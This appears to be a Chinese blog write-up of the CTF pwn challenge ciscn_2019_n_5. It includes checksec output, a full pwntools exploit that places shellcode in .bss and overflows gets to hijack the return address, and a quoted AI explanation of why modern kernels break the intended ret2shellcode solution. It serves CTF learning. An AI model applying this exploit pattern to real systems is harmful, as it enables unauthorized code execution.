---
title: pwn解题-ciscn_2019_n_5
date: 2026-12-03 03:55:41
description: NX 关闭的 64 位栈溢出：第一次输入在 .bss 的 name 里布置 shellcode，第二次用 gets 溢出把返回地址劫持过去。顺便记一笔——这道老 ret2shellcode 题搬到现代内核后预期解失效，只剩 ret2libc 走得通。
categories: CTF
tags:
  - pwn
  - stack-overflow
  - ret2shellcode
---

file chall：

```text
chall: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=9e420b4efe941251c692c93a7089b49b4319f891, with debug_info, not stripped
```

checksec file chall：

```text
RELRO          Stack Canary     CFI      NX           PIE           RPATH     RUNPATH     Symbols     SafeStack           Stack Clash  W^X Seg  Selfrando     Sanitizers  FORTIFY Lvl  GLIBCXX Assert  FORTIFY  Fortified  Fortifiable  Name
Partial RELRO  No Canary Found  Unknown  NX disabled  PIE Disabled  No RPATH  No RUNPATH  76 symbols  No SafeStack Found  No Probes    Enabled  No Selfrando  None        Unknown      Unknown         No       0          0            chall
```

比较关键的一点是 NX disabled ，意味着shellcode 可以执行

反编译：
main函数

![main 函数反编译](/images/posts/ciscn_2019_n_5/image.png)

可以看到有两个输入的地方，一个是read，注意第一个参数是0；一个是gets

反汇编：

![main 函数反汇编](/images/posts/ciscn_2019_n_5/image-1.png)

name的地址0x601080

![name 位于 .bss，char[100]](/images/posts/ciscn_2019_n_5/image-2.png)

一个长度为 100 字节的字符数组，没有溢出，但是意味着我们有一块已知地址的可以输入任意内容的地址空间

gets函数对应的缓冲区大小为32，算上rbp8，总共40字节

整个思路其实就是在第一次输入的时候，布置shellcode，在第二次输入的时候劫持返回地址，到我们的shellcode上

关于shellcode：

```python
shellcode = asm(shellcraft.sh())
```

shellcraft.sh()：生成一个用于打开系统终端（执行 /bin/sh）的汇编代码字符串。它会自动根据你之前设置的 context.arch（如 x86 或 x86_64）生成对应架构的汇编指令。

asm(...)：将上一步生成的文本形式汇编代码，汇编（编译）成 CPU 可以直接识别和执行的原始二进制机器码（字节序列），并赋值给变量 shellcode。

写exploit：

```python
from pwn import *

p = remote("ab0a9c4ff780fbe9d20c18bc.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="ab0a9c4ff780fbe9d20c18bc.tcp-ctf2.dasctf.com")

context.arch = 'amd64'
context.os = 'linux'

shellcode = asm(shellcraft.sh())
p.sendlineafter(b'tell me your name', shellcode)

payload = b'A' * 40 + p64(0x601080)
p.sendlineafter(b'What do you want to say to me?', payload)

p.interactive()
```

AI对于exploit的建议：
增加一条

```python
context.log_level = 'debug'  # 调试时查看收发内容
```

但是这个exploit是拿不到flag的
问了一下AI
不是题目出错了,也不是"故意要你打 ret2libc"。准确说是:这题的预期解(ret2shellcode)跟内核版本绑死了,换到现代内核就失效了。

分三点看:

1. 作者本来就是想让你打 ret2shellcode。 证据就是那个 GNU_STACK=RWE——作者特意把栈标成可执行,目的就是让你"写 shellcode 跳过去"。ciscn_2019_n_5 本来就是一道著名的 ret2shellcode 入门题。

2. 但它能不能成,取决于判题机内核。 2019 年原版判题机内核老,"可执行栈"会触发 READ_IMPLIES_EXEC,把 bss 也一起变可执行,所以当年跳 bss 能打通,这就是预期解。

3. DASCTF 把它重新部署到了现代内核上。 新内核(5.8+)对 64 位程序不再做 READ_IMPLIES_EXEC,bss 恢复 NX,于是作者的预期解被环境"悄悄打死了"。

所以本质是 "老题 + 新环境" 的错配,既不算二进制坏了(ELF 没问题),也不算出题人故意设计成 ret2libc。这种事在老 ret2shellcode 题被重新搬上现代平台时很常见。

关键是:题目没坏,还能做。 ret2libc 不依赖任何可执行内存,不管内核新旧都成立,所以它成了这题现在能走通的路——只是网上那些"写 bss 跳 shellcode"的老 writeup 已经过时了。你没做错,是跟着过时题解走进了坑。

主要是希望通过这道题目认识一下ret2shellcode，但是这也收获到了name的地址其实是在.bss里，解决了前面一直有的小困惑

小知识：
在 64 位（x86-64）二进制文件的反汇编中看到大量 e 开头的寄存器（如 eax、ebx、ecx、edi、esi 等），本质原因在于 x86-64 架构对 32 位指令集的向下兼容设计，以及编译器为了追求更高性能（缩小指令体积、节省内存带宽）所做的针对性优化

context.arch = 'amd64'：设置目标系统的 CPU 架构为 amd64（即 64 位的 x86_64 架构）。
这告诉工具在生成机器码（如 Shellcode）或进行反汇编时，使用 64 位的指令集、64 位寄存器（如 rax, rdi, rsp）以及 8 字节的指针大小。

context.os = 'linux'：设置目标系统的 操作系统为 linux。
这决定了系统调用（Syscall）的编号、调用约定以及默认生成 Shellcode 时使用的系统接口（例如在 Linux 64 位下执行 execve("/bin/sh", 0, 0) 对应的系统调用号是 59）。
